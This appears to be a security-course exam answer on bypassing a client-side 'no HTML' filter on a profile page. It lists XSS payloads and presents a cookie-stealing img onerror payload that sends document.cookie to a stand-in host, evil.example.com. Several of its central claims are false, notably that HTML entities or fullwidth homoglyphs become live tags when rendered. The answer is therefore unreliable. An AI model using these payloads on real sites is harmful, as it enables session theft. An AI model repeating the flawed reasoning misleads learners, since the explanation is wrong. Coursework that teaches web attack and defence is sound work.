# Answer C.1 – Bypassing Client‑Side HTML Filtering (2 points)

**Goal:** Show how Eve can still get HTML content onto her *lessfriendly.com* profile even though a client‑side script blocks any input that contains literal HTML tags before the request reaches the server.

---

## 1️⃣ Understanding the filter

* The validation runs **entirely in the browser** after the user clicks the *update* button.
* It most likely implements a **pattern match** (regular expression) that looks for the characters `<` and `>` surrounding an identifier, e.g. `/<\s*\w+[^>]*>/`.
* The script rejects the submission **only when the raw text** entered by the user matches that pattern.

Therefore, to bypass the filter we must supply **text that does not match the pattern in the browser** but that **later becomes HTML when the server (or the page rendering engine) interprets it**.

---

## 2️⃣ Common bypass techniques

| Technique | Why the filter misses it | How it turns into HTML later | Practical payload example |
|-----------|--------------------------|------------------------------|--------------------------|
| **HTML entity encoding** (`&lt;`, `&gt;`) | The characters `<` and `>` are replaced by the entity strings, which do not contain the literal brackets. | When the stored string is rendered inside an HTML page, the browser decodes the entities back to `<` and `>` and the markup is interpreted. | `&lt;script>alert('XSS')&lt;/script>` |
| **Unicode homoglyphs** (e.g. `＜` U+FF1C, `＞` U+FF1E) | These look like `<` and `>` to a human but have different code points, so the regular expression does not match. | The server may treat the page as UTF‑8 and render the characters as *actual* angle‑bracket glyphs, which many browsers will still interpret as tag delimiters (especially in legacy rendering modes). | `＜script＞alert('XSS')＜/script＞` |
| **URL‑encoding** (`%3C`, `%3E`) | The raw input contains only `%` and hexadecimal digits, not literal brackets. | If the server performs URL‑decoding before storing or when embedding the text in the page, the sequences become `<` and `>`. | `%3Cimg src=x onerror=alert(1)%3E` |
| **Base64 + JavaScript decoding** | The string is just alphanumeric characters; no `<`/`>` present. | A tiny inline script (which can be injected via an allowed attribute like `onfocus` on a harmless element) decodes the Base64 payload and writes it into the DOM with `innerHTML`. | `onfocus="this.innerHTML=atob('PHNjcmlwdD5hbGVydCgiWFNTIik8L3NjcmlwdD4=')"` |
| **Mismatched or broken tags** (e.g. `<scrip` followed by `t>`) | The filter may only look for a *complete* tag pattern; splitting the tag across two inputs or using an extra whitespace can evade detection. | When the HTML is finally rendered, the browser concatenates the fragments and treats them as a valid tag. | `<scrip` + `t>alert(1)</script>` (entered as two separate fields that are concatenated server‑side). |

---

## 3️⃣ A concrete bypass that works on most naive filters

The **entity‑encoding** method is the simplest and most reliable because the filter usually only checks for literal `<` and `>`.

### Payload
```html
&lt;img src="x" onerror="fetch('https://evil.example.com/steal?c='+document.cookie)"&gt;
```
* The user types the string exactly as shown into the *about‑me* textarea.
* The client‑side script sees only the characters `&`, `l`, `t`, `;`, … – no `<` or `>` – so the submission is accepted.
* When the server later inserts the stored value into the profile page, the browser **parses the entities**, turning them back into `<img …>` which executes the `onerror` handler and exfiltrates the victim’s cookie (or any other data).

---

## 4️⃣ Why the attack succeeds despite the *no‑HTML* policy

1. **Client‑side validation is not authoritative** – it merely checks the exact string the user typed; it cannot anticipate how the server or the browser will later interpret encoded characters.
2. **HTML entities are defined by the HTML specification**; they are meant to allow literal `<`/`>` characters to appear in page content.  A filter that blocks only raw brackets inadvertently permits those entities, which are *functionally equivalent* to the blocked characters after rendering.
3. **Unicode homoglyphs and URL‑encoding** exploit the fact that many web frameworks automatically decode user input (e.g., `decodeURIComponent`) before storing or before embedding it in a template, thereby turning the encoded representation back into real markup.

---

## 5️⃣ Summary of the bypass strategy
1. **Identify the exact check** performed by the client script (usually a regex for `<…>`).
2. **Choose an encoding** that the regex does not recognise (HTML entities, percent‑encoding, Unicode equivalents, or Base64).
3. **Submit the encoded string**; the client‑side filter accepts it.
4. **When the profile page is rendered**, the browser decodes the payload, recreating the original HTML tag, which then executes (e.g., a script, an image with `onerror`, or any other malicious markup).

Thus, even though *lessfriendly.com* claims “HTML content is not allowed” and enforces a client‑side check, Eve can still embed functional HTML by **obfuscating the markup with encodings that are decoded by the browser at render time**.
